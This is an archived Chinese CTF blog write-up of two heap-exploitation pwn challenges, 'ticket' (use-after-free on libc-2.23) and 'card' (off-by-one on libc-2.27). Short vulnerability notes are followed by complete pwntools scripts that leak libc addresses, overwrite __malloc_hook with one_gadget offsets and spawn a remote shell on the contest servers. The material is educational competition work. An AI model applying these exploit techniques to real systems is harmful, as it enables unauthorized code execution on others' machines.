---
title: DASCTFxBuuctf五月大联动
author: niyah
blog_name: -NIYAH-
blog_url: http://niyah.cn/
source_url: http://niyah.cn/CTF/DASCTFxBuuctf%E4%BA%94%E6%9C%88%E5%A4%A7%E8%81%94%E5%8A%A8
published_at: '2021-06-03'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- BUUCTF
- CTF
- DASCTF
- C语言
- Das
- IDA
- IO_FILE
- LLVM
- PWN
- PWNHUB
- UAF
- kernel
summary: 还得加油 libc-2.23 下的题目，漏洞点在于只要某个位置 + 6 的地方有值，就可以 free 该位置，之后将那个位置 + 6 位置清 0 1. 将输入信息的堆块申请两次，之后 free 掉 name 和（-2 和 -
  1）再显示信息就可以泄露堆地址 2. 利用 unsortedbin 切割后输出泄露出 libc...
license: 版权归原作者所有
content_hash: sha256:dbed24cc447f4ef60176c375535af7d0627ea39e008814af697ae75b3a74d27a
---

> **原文标题**：DASCTFxBuuctf五月大联动
> **作者 / 博客**：niyah（[-NIYAH-](http://niyah.cn/)）
> **原文链接**：<http://niyah.cn/CTF/DASCTFxBuuctf%E4%BA%94%E6%9C%88%E5%A4%A7%E8%81%94%E5%8A%A8>
> **发布日期**：2021-06-03 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

还得加油

# [#](#ticket) ticket

libc-2.23 下的题目，漏洞点在于只要某个位置 + 6 的地方有值，就可以 free 该位置，之后将那个位置 + 6 位置清 0

1. 将输入信息的堆块申请两次，之后 free 掉 name 和（-2 和 - 1）再显示信息就可以泄露堆地址
2. 利用 unsortedbin 切割后输出泄露出 libc 地址
3. 既然我们有堆地址，那么我们可以在 age 出伪造一个指针，这个指针指向一个堆块，那么加上之前申请的一个指针就有两个指针指向了同一个堆块，强行 uaf
4. 利用 relloc 调节栈帧再使用 onegadget getshell

```python
# -*- coding: utf-8 -*-
import sys
import os
from pwn import *
context.log_level = 'debug'

binary = 'ticket'
elf = ELF(binary)
libc = ELF("./libc-2.23.so")
context.binary = binary

DEBUG = 0
if DEBUG:
  p = process(binary)
  #p = process(["qemu-aarch64","-L","",binary])
  #p = process(["qemu-aarch64","-L","",-g,"1234",binary])
else:
  host = "node3.buuoj.cn"
  port =  29266
  p = remote(host,port)

l64 = lambda      :u64(p.recvuntil("\x7f")[-6:].ljust(8,"\x00"))
l32 = lambda      :u32(p.recvuntil("\xf7")[-4:].ljust(4,"\x00"))
sla = lambda a,b  :p.sendlineafter(str(a),str(b))
sa  = lambda a,b  :p.sendafter(str(a),str(b))
lg  = lambda name,data : p.success(name + ": 0x%x" % data)
se  = lambda payload: p.send(payload)
rl  = lambda      : p.recv()
sl  = lambda payload: p.sendline(payload)
ru  = lambda a     :p.recvuntil(str(a))

def dbg():
  gdb.attach(p)
  pause()

def cmd(num):
  sla(">>",num)

def add(id,size):
  cmd(1)
  sla("Index:",id)
  sla("size:",size)

def delete(id):
  cmd(2)
  sla("Index:",id)

def edit(id,text):
  cmd(3)
  sla("Index:",id)
  sla("remarks:",text)

def show(id):
  cmd(4)
  sla("Index:",id)

def show_info():
  cmd(6)

def info(addr):
  sa("Your name:","a"*0x20)
  sa("take off(wu hu qi fei): ","a"*0x20)
  sla("Your age: ",addr)

one_gad = [0x45216,0x4526a,0xf02a4,0xf1147]

info(1)
cmd(5)
info(1)

add(4,0x100) # 保证name+6地方有值
add(5,0x100)

delete(-2)
delete(-1)

show_info()

p.recvuntil("Saying: ")

heap_addr =  u64(p.recvuntil("\x0a")[0:-1].ljust(8,"\x00"))
lg("leak",heap_addr)

add(0,0x28)
add(1,0x28)

add(2,0x118)
add(3,0x118)
delete(2)
add(2,0x28)
show(2)

__malloc_hook = l64() - 360 - 16
lg("__malloc_hook",__malloc_hook)

libc_base = __malloc_hook - libc.sym["__malloc_hook"]
realloc = libc.sym["realloc"] + libc_base
one_gadget = libc_base + one_gad[0]

lg("realloc",realloc)
lg("libc_base",libc_base)

delete(2)
delete(-10)

add(2,0x60) #0x70大小可以与malloc处伪造堆块链到

cmd(5)
info(heap_addr+0x2b0+0x10)

delete(-3)

edit(2 ,p64(__malloc_hook - 0x23)) #构造两个指针指向同一堆块

delete(0)
delete(1)

add(0,0x68)
add(1,0x68)

payload = "a"*0xb + p64(one_gad[1] + libc_base) + p64(realloc +6)

edit(1, payload)

#dbg()

delete(-10)
cmd(5)

p.interactive()
```

# [#](#card) card

libc-2.27 off-by-one

```python
# -*- coding: utf-8 -*-
import sys
import os
from pwn import *
context.log_level = 'debug'

binary = 'card'
elf = ELF('card')
libc = ELF("libc.so")
context.binary = binary

DEBUG = 0
if DEBUG:
  p = process(binary)
  #p = process(["qemu-aarch64","-L","",binary])
  #p = process(["qemu-aarch64","-L","",-g,"1234",binary])
else:
  host = "node3.buuoj.cn"
  port =  25850
  p = remote(host,port)

l64 = lambda      :u64(p.recvuntil("\x7f")[-6:].ljust(8,"\x00"))
l32 = lambda      :u32(p.recvuntil("\xf7")[-4:].ljust(4,"\x00"))
sla = lambda a,b  :p.sendlineafter(str(a),str(b))
sa  = lambda a,b  :p.sendafter(str(a),str(b))
lg  = lambda name,data : p.success(name + ": 0x%x" % data)
se  = lambda payload: p.send(payload)
rl  = lambda      : p.recv()
sl  = lambda payload: p.sendline(payload)
ru  = lambda a     :p.recvuntil(str(a))

def dbg():
    gdb.attach(p)
    pause()

def cmd(num):
  sla("choice:",num)

def add(id,size,text):
  cmd(1)
  sla("card:",id)
  sla("power:",size)
  sla("quickly!",text)

def edit(id,text):
  cmd(2)
  sla("card",id)
  sla("show",text)

def delete(id):
  cmd(3)
  sla("card:",id)

def show(id):
  cmd(4)
  sla(":",id)

one_gadget = [0x4f2c5,0x4f322,0x10a38c]

for i in range(7):
  add(i,0x98,"aaaa")

add(7,0x98,"aaaa")
add(8,0x98,"aaaa")

for i in range(7):
  delete(i)

delete(7)
add(9,0x18,"aaa")
add(10,0x18,"aaa")
add(11,0x18,"aaa")

show(9)
l64()

__malloc_hook = l64() - 240 - 16
lg("leak",__malloc_hook)
libc_base = __malloc_hook - libc.sym["__malloc_hook"]

edit(9,"\x00"*0x18 + "\x41" )
delete(10)

add(10,0x38,"aaa")

delete(11)
payload = p64(0) *3 + p64(0x21) + p64(__malloc_hook)

edit(10,payload)

add(0,0x18,"aaa")
add(1,0x18,p64(one_gadget[2]+libc_base))

cmd(1)
sla("card:",3)
sla("power:",0x10)

p.interactive()
```
